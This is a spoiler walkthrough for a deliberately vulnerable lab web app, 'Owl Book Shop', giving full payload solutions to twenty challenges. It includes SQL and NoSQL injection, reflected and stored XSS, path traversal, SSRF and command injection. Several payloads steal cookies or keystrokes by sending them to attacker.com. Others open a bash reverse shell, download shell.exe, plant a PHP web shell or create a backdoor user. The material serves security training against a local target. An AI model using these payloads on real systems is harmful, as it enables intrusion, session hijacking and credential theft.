# 🦉 Owl Book Shop - Complete Walkthrough Guide

> **SPOILER ALERT!** This document contains complete solutions to all challenges.
> Only read if you're stuck or want to verify your solutions.

---

## 🚀 Quick Setup with Docker

```bash
cd owl-book-shop
docker-compose up -d
docker-compose exec app npm run seed
```

Access at: http://localhost:3000

---

## 🟢 EASY LEVEL - Complete Solutions

### Challenge 1: SQL Injection (GET) - 100 pts

**Target:** `GET /books/search?query=`

**Step-by-step:**

1. Visit: `/books`
2. Type anything in search, observe the URL: `/books/search?query=yoursearch`
3. Try: `/books/search?query='`
4. Notice the page doesn't error (blind) but we can extract data

**Solution Payloads:**

```bash
# Extract all users
/books/search?query=' UNION SELECT 1,2,3,username,password,email,role,8,9 FROM users--

# Dump database version
/books/search?query=' UNION SELECT 1,2,3,@@version,5,6,7,8,9--

# List all tables
/books/search?query=' UNION SELECT 1,2,3,table_name,5,6,7,8,9 FROM information_schema.tables--
```

**SQLMap:**
```bash
sqlmap -u "http://localhost:3000/books/search?query=test" --dbs
sqlmap -u "http://localhost:3000/books/search?query=test" -D owl_shop --tables
sqlmap -u "http://localhost:3000/books/search?query=test" -D owl_shop -T users --dump
```

---

### Challenge 2: SQL Injection (POST) - 100 pts

**Target:** `POST /login`

**Step-by-step:**

1. Go to login page: `/login`
2. Try normal login → fails
3. Try SQL injection

**Solution Payloads:**

```bash
# Bypass authentication (returns first user)
/login
username=admin'--&password=anything

# Bypass as any user
/login
username=' OR username='admin'--&password=anything

# Union-based to get admin
/login
username=1' UNION SELECT 1,'admin','5f4dcc3b5aa765d61d8327deb882cf99',4,'admin'--
password=password

# Register admin directly
/register
username=attacker&email=att@evil.com&password=pwned&role=admin
```

---

### Challenge 3: Reflected XSS - 100 pts

**Target:** `GET /books/search?query=`

**Step-by-step:**

1. Type in search box: `<script>alert(1)</script>`
2. Click search
3. See alert popup

**Solution Payloads:**

```bash
# Basic XSS
/books/search?query=<script>alert(document.domain)</script>

# Event handler
/books/search?query=<img src=x onerror=alert(1)>

# SVG
/books/search?query=<svg onload=alert('XSS')>

# Cookie stealing
/books/search?query=<script>fetch('http://attacker.com/'+document.cookie)</script>
```

---

### Challenge 4: Stored XSS - 150 pts

**Target:** `POST /book/1/review`

**Step-by-step:**

1. Login as any user
2. Go to any book detail page
3. Fill review form with XSS payload
4. Submit
5. Any page that displays the review triggers XSS

**Solution Payload:**

```html
<!-- Steal cookies -->
<script>
fetch('http://attacker.com/steal?cookie=' + encodeURIComponent(document.cookie));
</script>

<!-- Keylogger -->
<script>
document.onkeypress = function(e) {
    fetch('http://attacker.com/log?key=' + e.key);
}
</script>

<!-- Defacement -->
<script>
document.body.innerHTML = '<h1>HACKED</h1>';
</script>
```

**With session hijacking:**
```bash
# On attacker server
nc -lvp 80

# Payload
<script>document.location='http://your-ip/?c='+document.cookie</script>
```

---

## 🟡 MEDIUM LEVEL - Complete Solutions

### Challenge 5: IDOR - 200 pts

**Targets:**
- `GET /user/profile/:id`
- `GET /order/:id`

**Step-by-step:**

1. Login as `john_doe`
2. Visit `/user/profile/3` (your own profile)
3. Change to `/user/profile/1` → see admin profile!
4. For orders, visit `/order/1`, then `/order/2`, etc.

**Solution:**

```bash
# Access admin profile
curl "http://localhost:3000/user/profile/1"

# Access all orders (try different IDs)
curl "http://localhost:3000/order/1"
curl "http://localhost:3000/order/2"
curl "http://localhost:3000/order/3"
```

---

### Challenge 6: Path Traversal - 200 pts

**Targets:**
- `GET /file?path=`
- `GET /admin/logs?file=`

**Step-by-step:**

1. Try: `/file?path=../../etc/passwd`
2. Try: `/file?path=..%2F..%2F..%2Fetc%2Fpasswd`

**Solution Payloads:**

```bash
# Linux
/file?path=../../etc/passwd
/file?path=..%2F..%2F..%2Fetc%2Fpasswd
/file?path=../../app.js
/file?path=../../../package.json
/file?path=../../.env

# Windows
/file?path=..%5C..%5C..%5CWindows%5Cwin.ini
/file?path=..%5C..%5C..%5Cboot.ini

# Admin logs
/admin/logs?file=../app.js
/admin/logs?file=../../.env
```

---

### Challenge 7: SSRF - 250 pts

**Target:** `GET /fetch?url=`

**Step-by-step:**

1. Try internal services
2. Try AWS metadata endpoint

**Solution Payloads:**

```bash
# Localhost
/fetch?url=http://localhost:3000/admin/users
/fetch?url=http://127.0.0.1:3000/admin

# AWS Metadata (if running on AWS)
# NOTE: Won't work locally, but the code is vulnerable
/fetch?url=http://169.254.169.254/latest/meta-data/
/fetch?url=http://169.254.169.254/latest/user-data/
/fetch?url=http://169.254.169.254/latest/meta-data/instance-id

# Internal scanning
/fetch?url=http://192.168.1.1/
/fetch?url=http://10.0.0.1/
```

---

### Challenge 8: LFI - 200 pts

**Same as Path Traversal** - See Challenge 6

---

### Challenge 9: RFI - 250 pts

**Target:** `GET /remote-include?url=`

**Step-by-step:**

1. Create a malicious file on your server
2. Make the app fetch it

**Solution:**

```bash
# On your attack server
echo '<?php system($_GET["cmd"]); ?>' > shell.txt
python3 -m http.server 80

# Trigger RFI (won't execute PHP, but shows the vulnerability)
/remote-include?url=http://your-ip/shell.txt
```

**Note:** This app uses Node.js, so PHP won't execute, but some configurations might allow code injection through other means.

---

### Challenge 10: Rate Limit Bypass - 150 pts

**Target:** `GET /api/rate-test`

**Step-by-step:**

1. Hit the endpoint 11+ times
2. Get blocked (429)
3. Bypass using:

**Solution:**

```bash
# Rotate IPs
for i in {1..15}; do
    curl -H "X-Forwarded-For: 1.1.1.$i" http://localhost:3000/api/rate-test
done

# Use different headers
curl -H "X-Real-IP: 2.2.2.2" http://localhost:3000/api/rate-test
curl -H "X-Originating-IP: 3.3.3.3" http://localhost:3000/api/rate-test

# Burp Suite proxy rotation
```

---

## 🔴 HARD LEVEL - Complete Solutions

### Challenge 11: Command Injection (Linux) - 300 pts

**Target:** `POST /admin/backup/run`

**Step-by-step:**

1. Login as admin
2. Go to `/admin/backup`
3. Enter command and execute

**Solution Payloads:**

```bash
# Read files
command=; cat /etc/passwd
command=| cat /etc/passwd
command=&& cat /etc/passwd

# List directory
command=; ls -la /
command=`ls -la /`

# Read source code
command=; cat app.js
command=; cat package.json

# Reverse shell
command=; bash -i >& /dev/tcp/attacker-ip/port 0>&1

# Create backdoor user
command=; useradd -m -s /bin/bash backdoor
command=; echo 'backdoor:password' | chpasswd

# Read database credentials
command=; cat .env
command=; cat /etc/mysql/my.cnf
```

**Full Reverse Shell:**
```bash
# Attacker
nc -lvp 4444

# Payload
command=; bash -i >& /dev/tcp/YOUR-IP/4444 0>&1
```

---

### Challenge 12: Command Injection (Windows) - 300 pts

**Same technique, different commands:**

```cmd
; dir
& type C:\Windows\win.ini
| net user
&& ipconfig
; powershell -c "Invoke-WebRequest -Uri 'http://attacker/shell.exe' -OutFile 'C:\shell.exe'"
```

---

### Challenge 13: Role Bypass - 350 pts

**Target:** Token-based auth

**Step-by-step:**

1. Notice the hardcoded tokens in the code
2. Use them to access admin endpoints

**Solution:**

```bash
# Get admin access with token
curl -H "Authorization: Bearer admin-token-12345" http://localhost:3000/api/admin/sensitive-data

# Or use in cookie/session
# Modify session/cookie to have role: "admin"

# Access with superadmin token
curl -H "Authorization: Bearer super-secret-token" http://localhost:3000/api/admin/sensitive-data
```

**API Token Endpoints:**
```
admin-token-12345      → admin role
user-token-67890       → user role
super-secret-token     → superadmin role
```

---

### Challenge 14: DOM XSS - 300 pts

**Target:** `GET /redirect?url=`

**Solution:**

```bash
/redirect?url=javascript:alert(document.cookie)
/redirect?url=data:text/html,<script>alert(1)</script>
```

---

## 💀 IMPOSSIBLE LEVEL - Complete Solutions

### Challenge 15: Cloud ACL - 500 pts

**Target:** `Authorization` header bypass

**Solution:**

```bash
curl -H "Authorization: Bearer admin-token-12345" http://localhost:3000/api/admin/sensitive-data
```

**Response includes:**
- API keys
- Database credentials
- AWS access keys

---

### Challenge 16: Referrer Injection - 450 pts

**Target:** Cache poisoning / auth bypass

**Solution:**

```bash
/redirect?referer=https://trusted-bank.com&url=/admin/orders
```

This can be used to:
- Poison web caches
- Bypass referer-based authentication
- Manipulate analytics

---

### Challenge 17: Host Header Attack - 400 pts

**Solution:**

```bash
# Basic injection
curl -H "Host: evil.com" http://localhost:3000/vhost

# Password reset poisoning
curl -X POST -H "Host: evil.com" -d "email=admin@target.com" http://localhost:3000/forgot-password

# Internal routing bypass
curl -H "Host: admin.local" http://localhost:3000/admin
```

---

### Challenge 18: Excessive Privileges - 500 pts

**Step-by-step:**

1. Login as regular user (john_doe)
2. Try accessing admin endpoints

**Solution:**

```bash
# john_doe can access these (should be admin-only)
/config
/env
/debug/session
/admin/settings
```

---

### Challenge 19: Missing Authorization - 450 pts

**Target:** Endpoints without auth checks

**Solution:**

```bash
# All these should require admin but don't
GET /admin/export/users
GET /admin/backup
GET /admin/logs
```

---

### Challenge 20: NoSQL Injection (MongoDB) - 500 pts

**Targets:**
- `POST /api/mongo/login`
- `GET /api/mongo/users?username=`

**Vulnerable Code:**
```javascript
const query = {
    $where: `this.username == '${username}' && this.password == '${password}'`
};
```

**Solution Payloads:**

```bash
# Login bypass
POST /api/mongo/login
username=admin'||'1'=='1&password=anything

# NoSQL operators
POST /api/mongo/login
username[$ne]=admin&password[$ne]=anything

# Regex injection
GET /api/mongo/users?username[$regex]=^adm

# Extract all users
GET /api/mongo/users?username[$ne]=

# Using $where
POST /api/mongo/login
username=1'||true//
```

---

## 🎯 Bonus: Chaining Vulnerabilities

### Attack Chain Example:

1. **IDOR** to find admin user ID → ID: 1
2. **SQLi (GET)** to dump admin password hash
3. **Login** as admin with hash
4. **Command Injection** to get shell
5. **Excessive Privileges** to read `/config` for AWS keys
6. **SSRF** on AWS metadata for IAM credentials
7. **Cloud ACL** to access sensitive APIs

---

## 🏆 Flag Submission (if implemented)

Each challenge may have a flag hidden in:
- Database records
- Source code comments
- Environment variables
- Configuration files
- Hidden endpoints

Search for:
```bash
grep -r "flag{" /app
grep -r "OWL{" /app
grep -r "CTF{" /app
```

---

## 📞 Need Help?

If you're stuck:

1. Read the hints in the level page (click "Show Hint")
2. Check the vulnerability description
3. Review the source code at `/app.js`
4. Use Burp Suite to analyze requests
5. Try SQLMap for SQL injection

---

**Happy Hacking! 🔓**
